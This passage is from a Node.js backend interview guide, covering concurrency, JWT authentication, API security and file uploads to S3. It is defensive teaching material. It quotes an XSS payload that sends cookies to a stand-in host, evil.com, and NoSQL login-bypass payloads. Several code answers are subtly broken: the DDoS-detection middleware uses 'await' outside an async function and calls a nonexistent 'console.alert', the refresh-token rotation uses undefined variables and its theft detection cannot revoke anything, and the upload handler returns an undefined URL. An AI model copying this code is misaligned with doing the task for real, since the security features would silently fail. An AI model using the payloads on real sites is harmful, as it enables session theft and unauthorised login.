  res.json(payment);
});
```

---

<a id="q14-multiple-users-update-the-same-document-at-the-same-time-how-will-you-handle-it"></a>
### Q14. Multiple users update the same document at the same time. How will you handle it?

> **📖 Definition:** Concurrency control: when two users update the same record, the last write can silently overwrite the first (lost update). Use optimistic locking (version field) or atomic operators like `$inc`.
>
> **🏢 Real-time Example:** Two admins edit the same product's stock. Admin A sets 10, Admin B sets 5 based on old data. With `$inc: { stock: -1 }` or a `__v` version check, no update is lost. Same idea in ticket booking: two people cannot book the same seat.

**Answer:**

```javascript
// Problem: Race condition / Lost update
// User A reads: { stock: 10 }
// User B reads: { stock: 10 }
// User A writes: { stock: 9 }  (bought 1)
// User B writes: { stock: 9 }  (bought 1) — should be 8!

// Solution 1: Atomic operations (Best for counters)
await Product.updateOne(
  { _id: productId, stock: { $gte: 1 } }, // Check stock > 0
  { $inc: { stock: -1 } } // Atomic decrement
);

// Solution 2: Optimistic Locking (version field)
const productSchema = new mongoose.Schema({
  name: String,
  price: Number,
  __v: { type: Number, select: true } // version key
});

async function updateProduct(id, updates, expectedVersion) {
  const result = await Product.findOneAndUpdate(
    { _id: id, __v: expectedVersion },
    { ...updates, $inc: { __v: 1 } },
    { new: true }
  );
  
  if (!result) {
    throw new Error('Conflict: Document was modified by another user. Please retry.');
  }
  return result;
}

// Solution 3: MongoDB Transactions (for multi-document updates)
const session = await mongoose.startSession();
session.startTransaction();

try {
  const product = await Product.findById(productId).session(session);
  if (product.stock < quantity) throw new Error('Insufficient stock');
  
  await Product.updateOne(
    { _id: productId },
    { $inc: { stock: -quantity } }
  ).session(session);
  
  await Order.create([{ userId, productId, quantity }], { session });
  
  await session.commitTransaction();
} catch (error) {
  await session.abortTransaction();
  throw error;
} finally {
  session.endSession();
}

// Solution 4: Distributed Lock (Redis)
const lock = await redlock.acquire([`lock:product:${productId}`], 5000);
try {
  // Only one process can execute this at a time
  await processOrder(productId, quantity);
} finally {
  await lock.release();
}
```

---

<a id="scenario-3-authentication"></a>
## Scenario 3: Authentication

<a id="q15-jwt-token-expires-while-the-user-is-working-what-should-happen"></a>
### Q15. JWT token expires while the user is working. What should happen?

> **📖 Definition:** Access tokens are short-lived on purpose. A refresh token (long-lived) silently gets a new access token so the user is not logged out mid-work.
>
> **🏢 Real-time Example:** In Gmail you stay logged in for weeks. The 15-minute access token expires, the frontend gets a 401, calls `/refresh` with the refresh token, and retries the original request. The user notices nothing.

**Answer:**

Implement **Refresh Token** strategy:

```javascript
// Login endpoint - Issue both access & refresh tokens
app.post('/api/auth/login', async (req, res) => {
  const { email, password } = req.body;
  const user = await User.findOne({ email });
  
  if (!user || !(await bcrypt.compare(password, user.password))) {
    return res.status(401).json({ message: 'Invalid credentials' });
  }
  
  // Short-lived access token (15 minutes)
  const accessToken = jwt.sign(
    { userId: user._id, role: user.role },
    process.env.JWT_SECRET,
    { expiresIn: '15m' }
  );
  
  // Long-lived refresh token (7 days)
  const refreshToken = jwt.sign(
    { userId: user._id },
    process.env.REFRESH_SECRET,
    { expiresIn: '7d' }
  );
  
  // Store refresh token in DB (for invalidation)
  await RefreshToken.create({ token: refreshToken, userId: user._id });
  
  // Send refresh token as HTTP-only cookie
  res.cookie('refreshToken', refreshToken, {
    httpOnly: true,
    secure: true,
    sameSite: 'strict',
    maxAge: 7 * 24 * 60 * 60 * 1000
  });
  
  res.json({ accessToken });
});

// Refresh endpoint
app.post('/api/auth/refresh', async (req, res) => {
  const { refreshToken } = req.cookies;
  
  if (!refreshToken) return res.status(401).json({ message: 'No refresh token' });
  
  // Check if token exists in DB (not invalidated)
  const storedToken = await RefreshToken.findOne({ token: refreshToken });
  if (!storedToken) return res.status(403).json({ message: 'Token revoked' });
  
  try {
    const decoded = jwt.verify(refreshToken, process.env.REFRESH_SECRET);
    
    const newAccessToken = jwt.sign(
      { userId: decoded.userId },
      process.env.JWT_SECRET,
      { expiresIn: '15m' }
    );
    
    res.json({ accessToken: newAccessToken });
  } catch (error) {
    return res.status(403).json({ message: 'Invalid refresh token' });
  }
});
```

**Frontend (Axios interceptor):**
```javascript
// Automatically refresh token when 401 received
axios.interceptors.response.use(
  (response) => response,
  async (error) => {
    const originalRequest = error.config;
    
    if (error.response?.status === 401 && !originalRequest._retry) {
      originalRequest._retry = true;
      
      try {
        const { data } = await axios.post('/api/auth/refresh');
        localStorage.setItem('accessToken', data.accessToken);
        originalRequest.headers.Authorization = `Bearer ${data.accessToken}`;
        return axios(originalRequest); // Retry original request
      } catch (refreshError) {
        // Refresh failed - redirect to login
        window.location.href = '/login';
      }
    }
    
    return Promise.reject(error);
  }
);
```

---

<a id="q16-a-user-logs-out-how-will-you-invalidate-the-jwt"></a>
### Q16. A user logs out. How will you invalidate the JWT?

> **📖 Definition:** JWTs are stateless, so the server cannot 'delete' them. Logout is handled by removing tokens client-side, deleting the refresh token in DB, or keeping a blacklist in Redis until expiry.
>
> **🏢 Real-time Example:** A user logs out on a shared office computer. The server deletes the refresh token and adds the access token's ID to a Redis blacklist with TTL equal to its remaining life.

**Answer:**

JWTs are stateless — you can't truly "invalidate" them. Solutions:

```javascript
// Solution 1: Token Blacklist (Redis)
app.post('/api/auth/logout', authMiddleware, async (req, res) => {
  const token = req.headers.authorization.split(' ')[1];
  const decoded = jwt.decode(token);
  const ttl = decoded.exp - Math.floor(Date.now() / 1000); // Remaining time
  
  // Add to blacklist with same TTL as token expiry
  await redis.setEx(`blacklist:${token}`, ttl, 'revoked');
  
  // Also remove refresh token
  await RefreshToken.deleteMany({ userId: req.user.id });
  res.clearCookie('refreshToken');
  
  res.json({ message: 'Logged out successfully' });
});

// Check blacklist in auth middleware
const authMiddleware = async (req, res, next) => {
  const token = req.headers.authorization?.split(' ')[1];
  
  // Check if token is blacklisted
  const isBlacklisted = await redis.get(`blacklist:${token}`);
  if (isBlacklisted) return res.status(401).json({ message: 'Token revoked' });
  
  try {
    const decoded = jwt.verify(token, process.env.JWT_SECRET);
    req.user = decoded;
    next();
  } catch (error) {
    res.status(401).json({ message: 'Invalid token' });
  }
};

// Solution 2: Token Version (DB check)
// Store a tokenVersion in user document
// Increment on logout, verify version in middleware
const userSchema = new mongoose.Schema({
  email: String,
  password: String,
  tokenVersion: { type: Number, default: 0 }
});

// On logout:
await User.updateOne({ _id: userId }, { $inc: { tokenVersion: 1 } });

// In middleware, check version matches
```

---

<a id="q17-someone-steals-a-jwt-token-how-can-you-reduce-the-impact"></a>
### Q17. Someone steals a JWT token. How can you reduce the impact?

> **📖 Definition:** Token theft mitigation: short expiry, httpOnly cookies, HTTPS, refresh token rotation, and the ability to revoke sessions.
>
> **🏢 Real-time Example:** If an attacker steals a token from a banking app, a 15-minute expiry limits the damage, and refresh token rotation detects reuse and logs the user out of all devices.

**Answer:**

1. **Short expiry time** (15 minutes max for access tokens)
2. **Bind token to device/IP:**
```javascript
const accessToken = jwt.sign({
  userId: user._id,
  ip: req.ip,
  userAgent: req.headers['user-agent']
}, JWT_SECRET, { expiresIn: '15m' });

// Verify in middleware
const authMiddleware = (req, res, next) => {
  const decoded = jwt.verify(token, JWT_SECRET);
  if (decoded.ip !== req.ip) {
    return res.status(401).json({ message: 'Token used from different IP' });
  }
  next();
};
```

3. **Refresh token rotation:**
```javascript
app.post('/api/auth/refresh', async (req, res) => {
  const { refreshToken } = req.cookies;
  const storedToken = await RefreshToken.findOne({ token: refreshToken });
  
  if (!storedToken) {
    // Token reuse detected! Revoke all tokens for this user
    await RefreshToken.deleteMany({ userId: storedToken?.userId });
    return res.status(403).json({ message: 'Possible token theft detected' });
  }
  
  // Delete old refresh token
  await RefreshToken.deleteOne({ token: refreshToken });
  
  // Issue new refresh token (rotation)
  const newRefreshToken = jwt.sign({ userId: decoded.userId }, REFRESH_SECRET, { expiresIn: '7d' });
  await RefreshToken.create({ token: newRefreshToken, userId: decoded.userId });
  
  res.cookie('refreshToken', newRefreshToken, { httpOnly: true, secure: true });
  res.json({ accessToken: newAccessToken });
});
```

4. **Use HTTP-only, Secure cookies** instead of localStorage
5. **Implement logout from all devices**

---

<a id="q18-admin-should-access-only-admin-apis-how-will-you-implement-it"></a>
### Q18. Admin should access only admin APIs. How will you implement it?

> **📖 Definition:** RBAC (Role-Based Access Control): each user has a role, and middleware checks the role before allowing access to a route.
>
> **🏢 Real-time Example:** In an e-commerce app, a customer must not call `DELETE /products/:id`. The `authorize('admin')` middleware returns 403 Forbidden for non-admins.

**Answer:**

```javascript
// Role-Based Access Control (RBAC)

// 1. Store role in user model
const userSchema = new mongoose.Schema({
  email: String,
  password: String,
  role: { type: String, enum: ['user', 'admin', 'moderator'], default: 'user' }
});

// 2. Include role in JWT
const token = jwt.sign({ userId: user._id, role: user.role }, JWT_SECRET);

// 3. Create role-checking middleware
const authorize = (...allowedRoles) => {
  return (req, res, next) => {
    if (!req.user) {
      return res.status(401).json({ message: 'Not authenticated' });
    }
    if (!allowedRoles.includes(req.user.role)) {
      return res.status(403).json({ message: 'Forbidden: Insufficient permissions' });
    }
    next();
  };
};

// 4. Use in routes
// Only admins can delete users
router.delete('/users/:id', authMiddleware, authorize('admin'), deleteUser);

// Admins and moderators can update products
router.put('/products/:id', authMiddleware, authorize('admin', 'moderator'), updateProduct);

// Any authenticated user can view products
router.get('/products', authMiddleware, authorize('user', 'admin', 'moderator'), getProducts);

// 5. For more complex permissions:
const permissions = {
  admin: ['read', 'write', 'delete', 'manage_users'],
  moderator: ['read', 'write', 'delete'],
  user: ['read', 'write']
};

const checkPermission = (requiredPermission) => {
  return (req, res, next) => {
    const userPermissions = permissions[req.user.role] || [];
    if (!userPermissions.includes(requiredPermission)) {
      return res.status(403).json({ message: 'Permission denied' });
    }
    next();
  };
};
```

---

<a id="q19-users-are-making-requests-without-authentication-how-will-you-secure-the-apis"></a>
### Q19. Users are making requests without authentication. How will you secure the APIs?

> **📖 Definition:** Authentication middleware verifies the identity (valid JWT) on every protected route before the controller runs. No token or invalid token returns 401 Unauthorized.
>
> **🏢 Real-time Example:** A `/profile` route without auth lets anyone read other users' data by guessing IDs. Adding `authMiddleware` to the router protects all routes under it at once.

**Answer:**

```javascript
// 1. Authentication Middleware (apply globally or per route)
const authMiddleware = (req, res, next) => {
  const authHeader = req.headers.authorization;
  
  if (!authHeader || !authHeader.startsWith('Bearer ')) {
    return res.status(401).json({ message: 'Access token required' });
  }
  
  const token = authHeader.split(' ')[1];
  
  try {
    const decoded = jwt.verify(token, process.env.JWT_SECRET);
    req.user = decoded;
    next();
  } catch (error) {
    if (error.name === 'TokenExpiredError') {
      return res.status(401).json({ message: 'Token expired', code: 'TOKEN_EXPIRED' });
    }
    return res.status(401).json({ message: 'Invalid token' });
  }
};

// 2. Apply to all routes except public ones
// Public routes
app.use('/api/auth', authRoutes);
app.use('/api/public', publicRoutes);

// Protected routes (middleware applied)
app.use('/api/users', authMiddleware, userRoutes);
app.use('/api/products', authMiddleware, productRoutes);
app.use('/api/orders', authMiddleware, orderRoutes);

// 3. API Key for service-to-service communication
const apiKeyMiddleware = (req, res, next) => {
  const apiKey = req.headers['x-api-key'];
  if (!apiKey || apiKey !== process.env.SERVICE_API_KEY) {
    return res.status(401).json({ message: 'Invalid API key' });
  }
  next();
};

// 4. Rate limiting for public endpoints
const rateLimit = require('express-rate-limit');
const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15 minutes
  max: 5, // 5 attempts
  message: 'Too many login attempts, try again after 15 minutes'
});
app.use('/api/auth/login', loginLimiter);
```

---

<a id="scenario-4-security"></a>
## Scenario 4: Security

<a id="q20-your-api-is-receiving-10000-requests-per-minute-from-one-ip-what-will-you-do"></a>
### Q20. Your API is receiving 10,000 requests per minute from one IP. What will you do?

> **📖 Definition:** Rate limiting restricts how many requests a client can make in a time window, protecting against brute force, scraping and DoS.
>
> **🏢 Real-time Example:** A login API gets 10,000 requests/min from one IP guessing passwords. `express-rate-limit` allows 5 attempts per 15 minutes per IP, and a WAF or Cloudflare can block the IP at the edge.

**Answer:**

```javascript
// 1. Rate Limiting (express-rate-limit)
const rateLimit = require('express-rate-limit');

const generalLimiter = rateLimit({
  windowMs: 1 * 60 * 1000, // 1 minute
  max: 100, // 100 requests per minute per IP
  message: { error: 'Too many requests, please try again later' },
  standardHeaders: true,
  legacyHeaders: false
});

app.use(generalLimiter);

// 2. Stricter limit for sensitive endpoints
const authLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  max: 5,
  skipSuccessfulRequests: true // Only count failed attempts
});
app.use('/api/auth/login', authLimiter);

// 3. Redis-based rate limiting (for distributed systems)
const RedisStore = require('rate-limit-redis');
const limiter = rateLimit({
  store: new RedisStore({ client: redisClient }),
  windowMs: 60 * 1000,
  max: 100
});

// 4. IP Blocking for known abusers
const blockedIPs = new Set();

app.use((req, res, next) => {
  if (blockedIPs.has(req.ip)) {
    return res.status(403).json({ message: 'IP blocked' });
  }
  next();
});

// 5. At infrastructure level:
// - AWS WAF (Web Application Firewall)
// - Cloudflare DDoS protection
// - Nginx rate limiting:
// limit_req_zone $binary_remote_addr zone=api:10m rate=100r/m;

// 6. Detect and alert
app.use((req, res, next) => {
  // Track requests per IP
  const count = await redis.incr(`requests:${req.ip}`);
  await redis.expire(`requests:${req.ip}`, 60);
  
  if (count > 1000) {
    console.alert(`Possible DDoS from ${req.ip}: ${count} requests/min`);
    blockedIPs.add(req.ip);
  }
  next();
});
```

---

<a id="q21-someone-is-trying-sqlnosql-injection-how-will-you-prevent-it"></a>
### Q21. Someone is trying SQL/NoSQL Injection. How will you prevent it?

> **📖 Definition:** Injection attacks send malicious input that the DB interprets as a command. In MongoDB, an object like `{ $ne: null }` can bypass login. Prevent it with input validation and sanitization.
>
> **🏢 Real-time Example:** An attacker sends `{ "email": {"$ne": null}, "password": {"$ne": null} }` to the login API and logs in as the first user. `express-mongo-sanitize` and Joi/Zod validation block this.

**Answer:**

```javascript
// NoSQL Injection Example:
// Attacker sends: { "email": { "$gt": "" }, "password": { "$gt": "" } }
// This would match ALL users!

// 1. Input Validation with express-validator
const { body, validationResult } = require('express-validator');

app.post('/api/auth/login', [
  body('email').isEmail().normalizeEmail(),
  body('password').isString().isLength({ min: 6, max: 100 })
], async (req, res) => {
  const errors = validationResult(req);
  if (!errors.isEmpty()) {
    return res.status(400).json({ errors: errors.array() });
  }
  // Safe to proceed
});

// 2. Sanitize input (mongo-sanitize)
const mongoSanitize = require('express-mongo-sanitize');
app.use(mongoSanitize()); // Removes $ and . from req.body, req.query, req.params

// 3. Type checking before query
app.post('/api/auth/login', async (req, res) => {
  const { email, password } = req.body;
  
  // Ensure string type (prevents object injection)
  if (typeof email !== 'string' || typeof password !== 'string') {
    return res.status(400).json({ message: 'Invalid input types' });
  }
  
  const user = await User.findOne({ email: email.toLowerCase() });
  // ...
});

// 4. Use parameterized queries (for SQL databases)
// BAD:
// const query = `SELECT * FROM users WHERE email = '${email}'`;
// GOOD:
// const query = 'SELECT * FROM users WHERE email = $1';
// db.query(query, [email]);

// 5. Joi validation schema
const Joi = require('joi');

const loginSchema = Joi.object({
  email: Joi.string().email().required(),
  password: Joi.string().min(6).max(100).required()
});

app.post('/api/auth/login', async (req, res) => {
  const { error } = loginSchema.validate(req.body);
  if (error) return res.status(400).json({ message: error.details[0].message });
});
```

---

<a id="q22-how-do-you-protect-against-xss-attacks"></a>
### Q22. How do you protect against XSS attacks?

> **📖 Definition:** XSS (Cross-Site Scripting) is when an attacker injects JavaScript into a page that other users view. Prevent it by escaping output, using CSP headers and httpOnly cookies.
>
> **🏢 Real-time Example:** On a comment section, someone posts `<script>steal(document.cookie)</script>`. Without escaping, every visitor's browser runs it. React escapes by default, but `dangerouslySetInnerHTML` bypasses that.

**Answer:**

```javascript
// XSS = Cross-Site Scripting
// Attacker injects: <script>fetch('evil.com/steal?cookie='+document.cookie)</script>

// 1. Helmet.js - sets security headers
const helmet = require('helmet');
app.use(helmet()); // Sets Content-Security-Policy, X-XSS-Protection, etc.

// 2. Sanitize user input before storing
const sanitizeHtml = require('sanitize-html');

app.post('/api/products', async (req, res) => {
  const cleanDescription = sanitizeHtml(req.body.description, {
    allowedTags: ['b', 'i', 'em', 'strong', 'p'],
    allowedAttributes: {}
  });
  
  await Product.create({
    name: req.body.name,
    description: cleanDescription // Stripped of malicious scripts
  });
});

// 3. Content Security Policy
app.use(helmet.contentSecurityPolicy({
  directives: {
    defaultSrc: ["'self'"],
    scriptSrc: ["'self'"], // Only allow scripts from same origin
    styleSrc: ["'self'", "'unsafe-inline'"],
    imgSrc: ["'self'", "data:", "https:"],
    connectSrc: ["'self'", "https://api.yourdomain.com"]
  }
}));

// 4. HTTP-Only cookies (JavaScript can't access them)
res.cookie('token', refreshToken, {
  httpOnly: true,    // Can't be accessed via document.cookie
  secure: true,      // Only sent over HTTPS
  sameSite: 'strict' // Not sent with cross-origin requests
});

// 5. React automatically escapes JSX (frontend protection)
// This is safe in React:
// <p>{userInput}</p>  -- React escapes HTML entities
// This is DANGEROUS:
// <div dangerouslySetInnerHTML={{ __html: userInput }} />  -- NEVER with user input!

// 6. Encode output
const escapeHtml = (str) => {
  return str.replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#039;');
};
```

---

<a id="q23-api-is-exposed-publicly-what-security-measures-will-you-implement-before-deployment"></a>
### Q23. API is exposed publicly. What security measures will you implement before deployment?

> **📖 Definition:** Pre-deployment hardening: HTTPS, helmet headers, CORS, rate limiting, validation, secrets in env/vault, least-privilege access, dependency audit and logging.
>
> **🏢 Real-time Example:** Before launching a payment API, the team runs `npm audit`, enables helmet and CORS for only their domain, moves DB passwords to AWS Secrets Manager, and sets rate limits.

**Answer:**

```javascript
// Security Checklist for Production APIs:

const express = require('express');
const helmet = require('helmet');
const cors = require('cors');
const rateLimit = require('express-rate-limit');
const mongoSanitize = require('express-mongo-sanitize');
const hpp = require('hpp');

const app = express();

// 1. Helmet - Security headers
app.use(helmet());

// 2. CORS - Restrict origins
app.use(cors({
  origin: ['https://yourfrontend.com'],
  methods: ['GET', 'POST', 'PUT', 'DELETE'],
  credentials: true
}));

// 3. Rate Limiting
app.use(rateLimit({ windowMs: 15 * 60 * 1000, max: 100 }));

// 4. Body size limit (prevent large payload attacks)
app.use(express.json({ limit: '10kb' }));

// 5. NoSQL injection prevention
app.use(mongoSanitize());

// 6. HTTP Parameter Pollution prevention
app.use(hpp());

// 7. HTTPS only (redirect HTTP to HTTPS)
app.use((req, res, next) => {
  if (req.headers['x-forwarded-proto'] !== 'https') {
    return res.redirect(`https://${req.headers.host}${req.url}`);
  }
  next();
});

// 8. Remove X-Powered-By header
app.disable('x-powered-by');

// 9. Input validation on ALL endpoints
// 10. Authentication & Authorization on protected routes
// 11. Error handling that doesn't leak stack traces
app.use((err, req, res, next) => {
  console.error(err); // Log full error
  res.status(err.statusCode || 500).json({
    message: process.env.NODE_ENV === 'production' 
      ? 'Something went wrong' 
      : err.message
  });
});

// 12. Environment variables for secrets (never hardcode)
// 13. Database connection with authentication
// 14. Enable audit logging
// 15. Regular dependency updates (npm audit)
```

---

<a id="q24-passwords-are-stored-in-plain-text-in-an-old-project-how-would-you-migrate-to-hashed-passwords"></a>
### Q24. Passwords are stored in plain text in an old project. How would you migrate to hashed passwords?

> **📖 Definition:** Password hashing: passwords must be stored as salted one-way hashes (bcrypt/argon2), never plain text. Migration means hashing existing passwords gradually.
>
> **🏢 Real-time Example:** An old project leaks its DB. Plain-text passwords expose every user. Migration: on each user's next login, verify the old password, hash it with bcrypt and save, then clear the plain value.

**Answer:**

```javascript
const bcrypt = require('bcryptjs');

// Migration script (run once)
async function migratePasswords() {
  const users = await User.find({ passwordMigrated: { $ne: true } });
  
  console.log(`Migrating ${users.length} users...`);
  
  let migrated = 0;
  for (const user of users) {
    try {
      const hashedPassword = await bcrypt.hash(user.password, 12);
      await User.updateOne(
        { _id: user._id },
        { 
          $set: { password: hashedPassword, passwordMigrated: true }
        }
      );
      migrated++;
      if (migrated % 1000 === 0) console.log(`Migrated ${migrated}/${users.length}`);
    } catch (error) {
      console.error(`Failed for user ${user._id}:`, error.message);
    }
  }
  
  console.log(`Migration complete: ${migrated} users migrated`);
}

// Updated login that handles both old and new passwords during migration
async function login(email, password) {
  const user = await User.findOne({ email });
  if (!user) throw new Error('Invalid credentials');
  
  if (user.passwordMigrated) {
    // New flow: compare with hash
    const isValid = await bcrypt.compare(password, user.password);
    if (!isValid) throw new Error('Invalid credentials');
  } else {
    // Legacy flow: direct comparison, then migrate
    if (user.password !== password) throw new Error('Invalid credentials');
    
    // Migrate this user's password now
    const hashed = await bcrypt.hash(password, 12);
    await User.updateOne(
      { _id: user._id },
      { $set: { password: hashed, passwordMigrated: true } }
    );
  }
  
  return generateToken(user);
}

// After all users have logged in at least once (or after batch migration):
// Remove the passwordMigrated field
// Force password reset for users who haven't logged in
```

---

<a id="scenario-5-file-upload"></a>
## Scenario 5: File Upload

<a id="q25-users-upload-5-gb-videos-how-will-you-handle-them"></a>
### Q25. Users upload 5 GB videos. How will you handle them?

> **📖 Definition:** Large file uploads should bypass your server. Use direct-to-S3 uploads via presigned URLs and multipart upload so the file is chunked and resumable.
>
> **🏢 Real-time Example:** On YouTube-like uploads, the browser uploads a 5 GB video straight to S3 in 10 MB chunks using a presigned URL. If the network drops, only the failed chunk is retried. The Node server only stores metadata.

**Answer:**

```javascript
// NEVER load 5GB into memory! Use multipart/chunked upload.

// Solution 1: Chunked Upload (Client splits file into parts)
// Frontend:
async function uploadLargeFile(file) {
  const CHUNK_SIZE = 5 * 1024 * 1024; // 5MB chunks
  const totalChunks = Math.ceil(file.size / CHUNK_SIZE);
  const uploadId = crypto.randomUUID();
  
  for (let i = 0; i < totalChunks; i++) {
    const chunk = file.slice(i * CHUNK_SIZE, (i + 1) * CHUNK_SIZE);
    const formData = new FormData();
    formData.append('chunk', chunk);
    formData.append('chunkIndex', i);
    formData.append('totalChunks', totalChunks);
    formData.append('uploadId', uploadId);
    
    await axios.post('/api/upload/chunk', formData, {
      onUploadProgress: (p) => {
        const overall = ((i * CHUNK_SIZE + p.loaded) / file.size) * 100;
        setProgress(overall);
      }
    });
  }
  
  // Merge chunks
  await axios.post('/api/upload/complete', { uploadId, totalChunks });
}

// Backend:
app.post('/api/upload/chunk', upload.single('chunk'), async (req, res) => {
  const { uploadId, chunkIndex } = req.body;
  const chunkPath = `./temp/${uploadId}/chunk_${chunkIndex}`;
  await fs.promises.mkdir(`./temp/${uploadId}`, { recursive: true });
  await fs.promises.rename(req.file.path, chunkPath);
  res.json({ received: chunkIndex });
});

app.post('/api/upload/complete', async (req, res) => {
  const { uploadId, totalChunks } = req.body;
  const outputPath = `./uploads/${uploadId}.mp4`;
  const writeStream = fs.createWriteStream(outputPath);
  
  for (let i = 0; i < totalChunks; i++) {
    const chunkPath = `./temp/${uploadId}/chunk_${i}`;
    const data = await fs.promises.readFile(chunkPath);
    writeStream.write(data);
  }
  writeStream.end();
  
  // Upload to S3
  await uploadToS3(outputPath);
  // Cleanup temp files
  await fs.promises.rm(`./temp/${uploadId}`, { recursive: true });
  
  res.json({ message: 'Upload complete', url: s3Url });
});

// Solution 2: S3 Presigned URL (Recommended for production)
// Client uploads directly to S3, bypasses your server
const AWS = require('aws-sdk');
const s3 = new AWS.S3();

app.post('/api/upload/presigned-url', authMiddleware, async (req, res) => {
  const { fileName, fileType } = req.body;
  const key = `videos/${req.user.id}/${Date.now()}_${fileName}`;
  
  const url = await s3.getSignedUrlPromise('putObject', {
    Bucket: 'my-videos-bucket',
    Key: key,
    ContentType: fileType,
    Expires: 3600 // URL valid for 1 hour
  });
  
  res.json({ uploadUrl: url, key });
});

// Solution 3: S3 Multipart Upload (for very large files)
app.post('/api/upload/initiate', async (req, res) => {
  const multipart = await s3.createMultipartUpload({
    Bucket: 'my-bucket',
    Key: `videos/${req.body.fileName}`
  }).promise();
  
  res.json({ uploadId: multipart.UploadId });
});
```

---

<a id="q26-users-upload-100-images-simultaneously-what-problems-can-occur"></a>
### Q26. Users upload 100 images simultaneously. What problems can occur?

> **📖 Definition:** Concurrent uploads can exhaust memory, disk, bandwidth and connections. Use streaming, limits, queues and cloud storage.
>
> **🏢 Real-time Example:** On a wedding photo-sharing site, 100 guests upload at once. Buffering all images in RAM crashes the server. Streaming to S3 with size limits and a queue for thumbnails keeps it stable.

**Answer:**

**Problems:**
- Memory overflow (100 images × 5MB = 500MB in memory)
- File descriptor limit exceeded
- Server becomes unresponsive
- Disk space fills up if temp files aren't cleaned

**Solutions:**

```javascript
const multer = require('multer');

// 1. Limit concurrent uploads
const upload = multer({
  storage: multer.diskStorage({
    destination: './temp-uploads',
    filename: (req, file, cb) => cb(null, `${Date.now()}-${file.originalname}`)
  }),
  limits: {
    fileSize: 5 * 1024 * 1024, // 5MB per file
    files: 10 // Max 10 files per request
  }
});

app.post('/api/images', upload.array('images', 10), processImages);

// 2. Queue-based processing (process one at a time)
const Queue = require('bull');
const imageQueue = new Queue('image-processing', { redis: redisConfig });

app.post('/api/images/batch', upload.array('images', 10), async (req, res) => {
  const jobs = req.files.map(file => 
    imageQueue.add({ filePath: file.path, userId: req.user.id })
  );
  
  const jobIds = await Promise.all(jobs);
  res.json({ message: 'Processing started', jobIds: jobIds.map(j => j.id) });
});

imageQueue.process(3, async (job) => { // Process 3 at a time
  const { filePath, userId } = job.data;
  const compressed = await sharp(filePath).resize(800).jpeg({ quality: 80 }).toBuffer();
  await uploadToS3(compressed);
  await fs.promises.unlink(filePath); // Cleanup
});

// 3. Frontend: Batch uploads with concurrency control
async function uploadImages(files) {
  const BATCH_SIZE = 3;
  for (let i = 0; i < files.length; i += BATCH_SIZE) {
    const batch = files.slice(i, i + BATCH_SIZE);
    await Promise.all(batch.map(file => uploadSingle(file)));
  }
}

// 4. Backpressure handling
app.use((req, res, next) => {
  const activeUploads = getActiveUploadCount();
  if (activeUploads > 50) {
    return res.status(503).json({ message: 'Server busy, try again later' });
  }
  next();
});
```

---

<a id="q27-how-will-you-validate-uploaded-files"></a>
### Q27. How will you validate uploaded files?

> **📖 Definition:** File validation checks type (MIME and magic bytes), size, name and content before accepting a file, since the extension can be faked.
>
> **🏢 Real-time Example:** A profile picture upload only accepts JPG/PNG under 2 MB. An attacker renames `virus.exe` to `photo.jpg`; checking the file's real signature (magic bytes) rejects it.

**Answer:**

```javascript
const multer = require('multer');
const fileType = require('file-type');

// 1. MIME type validation (don't trust Content-Type header alone!)
const allowedTypes = ['image/jpeg', 'image/png', 'image/webp', 'application/pdf'];

const upload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 5 * 1024 * 1024 },
  fileFilter: (req, file, cb) => {
    if (!allowedTypes.includes(file.mimetype)) {
      return cb(new Error('Invalid file type'), false);
    }
    cb(null, true);
  }
});

// 2. Validate ACTUAL file content (magic bytes)
app.post('/api/upload', upload.single('file'), async (req, res) => {
  // Check actual file type from content (not just extension/header)
  const type = await fileType.fromBuffer(req.file.buffer);
  
  if (!type || !allowedTypes.includes(type.mime)) {
    return res.status(400).json({ message: 'File content does not match allowed types' });
  }
  
  // 3. Check file dimensions for images
  const sharp = require('sharp');
  if (type.mime.startsWith('image/')) {
    const metadata = await sharp(req.file.buffer).metadata();
    if (metadata.width > 4000 || metadata.height > 4000) {
      return res.status(400).json({ message: 'Image too large (max 4000x4000)' });
    }
  }
  
  // 4. Scan for malware (in production)
  // await scanWithClamAV(req.file.buffer);
  
  // 5. Strip EXIF data (privacy)
  const cleanImage = await sharp(req.file.buffer)
    .rotate() // Auto-rotate based on EXIF
    .toBuffer();
  
  // 6. Rename file (never use original filename directly)
  const safeFilename = `${crypto.randomUUID()}.${type.ext}`;
  
  res.json({ message: 'File uploaded', filename: safeFilename });
});

// 7. Validate file extension
const path = require('path');
const allowedExtensions = ['.jpg', '.jpeg', '.png', '.pdf'];
const ext = path.extname(file.originalname).toLowerCase();
if (!allowedExtensions.includes(ext)) {
  return res.status(400).json({ message: 'Invalid file extension' });
}
```

---

<a id="q28-where-will-you-store-uploaded-files-in-aws"></a>
### Q28. Where will you store uploaded files in AWS?

> **📖 Definition:** Amazon S3 is object storage for files. Keep private files private and serve them via presigned URLs or CloudFront CDN.
>
> **🏢 Real-time Example:** An HR portal stores salary slips in a private S3 bucket and gives employees a presigned URL that expires in 5 minutes. Public product images go through CloudFront for speed.

**Answer:**

```javascript
// Amazon S3 is the standard for file storage

const AWS = require('aws-sdk');
const s3 = new AWS.S3({
  region: 'ap-south-1',
  accessKeyId: process.env.AWS_ACCESS_KEY,
  secretAccessKey: process.env.AWS_SECRET_KEY
});

// Upload to S3
async function uploadToS3(file, folder = 'uploads') {
  const key = `${folder}/${Date.now()}_${crypto.randomUUID()}${path.extname(file.originalname)}`;
  
  const params = {
    Bucket: process.env.S3_BUCKET,
    Key: key,
    Body: file.buffer,
    ContentType: file.mimetype,
    // ACL: 'private' // Don't make public by default
  };
  
  const result = await s3.upload(params).promise();
  return result.Location; // S3 URL
}

// Serve files through CloudFront CDN (faster, cheaper)
// CloudFront URL: https://d1234.cloudfront.net/uploads/image.jpg

// For private files, use presigned URLs
async function getPresignedUrl(key) {
  return s3.getSignedUrlPromise('getObject', {
    Bucket: process.env.S3_BUCKET,
    Key: key,
    Expires: 3600 // 1 hour
  });
}

// S3 Bucket structure:
// my-app-bucket/
// ├── uploads/
// │   ├── images/      (profile pics, thumbnails)
// │   ├── documents/   (PDFs, contracts)
// │   └── videos/      (user-uploaded videos)
// ├── processed/       (compressed/resized versions)
// └── temp/            (lifecycle rule: delete after 24h)

// S3 Lifecycle rules:
// - Move to S3 Glacier after 90 days (cheap archival)
// - Delete temp files after 1 day
